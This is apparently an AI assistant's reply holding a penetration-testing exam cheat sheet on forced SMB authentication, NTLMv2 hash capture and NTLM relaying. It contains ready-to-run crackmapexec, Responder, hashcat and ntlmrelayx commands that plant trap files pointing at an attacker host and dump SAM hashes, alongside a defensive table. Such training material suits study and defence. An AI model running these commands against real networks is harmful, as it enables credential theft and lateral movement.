
Here is the simplified, in-depth breakdown of the **Stealing Hashes** lecture, followed by the structured cheat sheet.

---


---

### 📋 Part 2: The Cheat Sheet

`
---
tags:
  - cpts
  - penetration-testing
  - "Active Directory"
  - "NTLM"
  - "Credential Access"
date: "2026-09-04"
status: complete
difficulty: intermediate
---

# Stealing Hashes & NTLM Relaying

> **🎯 Objective:** Exploit writable SMB shares to force user authentication, capture NTLMv2 hashes, and either crack them offline or relay them to compromise other hosts.

---

## 📋 Overview

By placing specially crafted files (like `.lnk` or `.searchConnector-ms`) in writable SMB shares, an attacker can force Windows Explorer to automatically authenticate to an attacker-controlled server. This leaks the user's NTLMv2 hash, which can be cracked offline or relayed in real-time to execute commands on other machines where the user has administrative rights.

**Key Concepts:**
- Forced Authentication via UNC Paths
- Writable SMB Share Exploitation
- NTLMv2 Hash Capturing (Responder) vs. Relaying (`ntlmrelayx`)
- OPSEC and Track Cleanup

---

## 🔍 Phase 1: Discovery & Preparation

### 1. Identify Writable Shares
Find shares where your current compromised account has `WRITE` or `READ,WRITE` permissions.
```bash
proxychains4 -q crackmapexec smb <TARGET_IP> -u <user> -p '<pass>' --shares
```

### 2. Identify Relay Targets (SMB Signing Disabled)
NTLM Relaying *only* works against machines with SMB Signing disabled.
```bash
proxychains4 -q crackmapexec smb <SUBNET>/24 --gen-relay-list relay_targets.txt
```

---

## 💥 Phase 2: Trap Deployment

> [!WARNING] OPSEC Warning
> Both `slinky` and `drop-sc` write files to disk. They are **not OPSEC safe** and may trigger EDR/AV alerts. Always clean up after use.

### Method A: Slinky (LNK Shortcuts)
Creates a shortcut with a malicious UNC icon path.
```bash
# Deploy the trap (SERVER is your attack/pivot IP)
proxychains4 -q crackmapexec smb <TARGET_IP> -u <user> -p '<pass>' -M slinky -o SERVER=<ATTACK_IP> NAME=important

# CLEANUP (Must specify NAME and CLEANUP=YES)
proxychains4 -q crackmapexec smb <TARGET_IP> -u <user> -p '<pass>' -M slinky -o NAME=important CLEANUP=YES
```

### Method B: drop-sc (Search Connectors)
Creates a `.searchConnector-ms` file. Often more reliable as Explorer parses it automatically.
```bash
# Deploy the trap (URL requires double backslashes)
proxychains4 -q crackmapexec smb <TARGET_IP> -u <user> -p '<pass>' -M drop-sc -o URL=\\\\<ATTACK_IP>\\share SHARE=IT-Tools FILENAME=secret

# CLEANUP (Must specify FILENAME and CLEANUP=True)
proxychains4 -q crackmapexec smb <TARGET_IP> -u <user> -p '<pass>' -M drop-sc -o CLEANUP=True FILENAME=secret
```

---

## ⚔️ Phase 3: Exploitation (Capture vs. Relay)

### Attack Vector 1: Capture & Crack (Responder)
Start Responder on your attack interface to catch the hash.
```bash
sudo responder -I tun0
```
Once caught, crack the NTLMv2 hash offline using Hashcat.
```bash
# Hashcat Mode 5600 is for NTLMv2
hashcat -m 5600 captured_hash.txt /usr/share/wordlists/rockyou.txt
```

### Attack Vector 2: NTLM Relay (Impacket)
Start `ntlmrelayx` to forward the authentication to a vulnerable target (from your `relay_targets.txt`).
```bash
# -tf: target file, -smb2support: required for modern Windows, --no-http: prevents HTTP relay conflicts
sudo proxychains4 -q ntlmrelayx.py -tf relay_targets.txt -smb2support --no-http
```
*Result: If the coerced user is a Local Admin on the relay target, `ntlmrelayx` will automatically dump the SAM database, allowing you to Pass-the-Hash.*

---

## 🗺️ Exam Mental Model

```text
Find Writable Share -> Start Responder OR ntlmrelayx -> Deploy Trap (slinky/drop-sc) -> Wait for User/Explorer to browse -> Capture Hash or Dump SAM -> CLEAN UP THE TRAP!
```

> [!SUCCESS] NTLM Relaying Rule of Thumb
> You **cannot** relay an NTLM hash back to the *same* machine that generated it (Reflection). You must relay it to a *different* machine where SMB signing is disabled and the victim has administrative privileges.

---

## 🛡️ Defensive Perspective

| Attack / Misconfiguration | Detection | Mitigation |
|---|---|---|
| Malicious LNK / Search Connectors | EDR alerting on `.lnk` or `.searchConnector-ms` creation in unusual directories or pointing to external IPs. | Restrict write access to SMB shares. Block `.searchConnector-ms` via AppLocker/WDAC. |
| NTLMv2 Hash Leaks | Network monitoring for SMB authentication requests (Port 445/139) to non-domain controllers or external IPs. | Disable NTLMv1. Enforce SMB Signing across the entire domain via GPO. |
| NTLM Relaying | SIEM alerts on successful SMB logins originating from unexpected IP addresses. | Enable SMB Signing. Implement EPA (Extended Protection for Authentication) on web servers. Restrict NTLM usage. |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Forced authentication exploits Windows Explorer's automatic fetching of icons/data from UNC paths.
> 2. `slinky` uses `.lnk` files; `drop-sc` uses `.searchConnector-ms` files. Both require a writable share.
> 3. **OPSEC:** These modules write to disk. **Always run the cleanup command** when finished. Note the syntax quirk: `CLEANUP=YES` for slinky, `CLEANUP=True` for drop-sc.
> 4. NTLM Relaying requires the target machine to have **SMB Signing Disabled**.
> 5. Hashcat module **5600** is used to crack captured NTLMv2 hashes.

---

## 🔗 Related Topics

- [[Impacket: ntlmrelayx.py]]
- [[Responder: LLMNR/NBT-NS Poisoning]]
- [[Active Directory: SMB Signing & Security]]
- [[Post-Exploitation: Pass-the-Hash (PtH)]]

---

## 🧪 Practice

- [ ] Identify a writable share on a target machine using `--shares`.
- [ ] Start `responder` on your attack host, deploy the `slinky` module, and capture a hash.
- [ ] Crack the captured NTLMv2 hash using `hashcat -m 5600`.
- [ ] Generate a relay list using `--gen-relay-list`, start `ntlmrelayx`, deploy the `drop-sc` module, and observe the SAM dump.
- [ ] **Crucial:** Practice the exact cleanup commands for both modules to ensure no artifacts are left behind.
```

Let me know if you are ready to move on to the **Command Execution** section, or if you have any questions about the mechanics of NTLM Relay!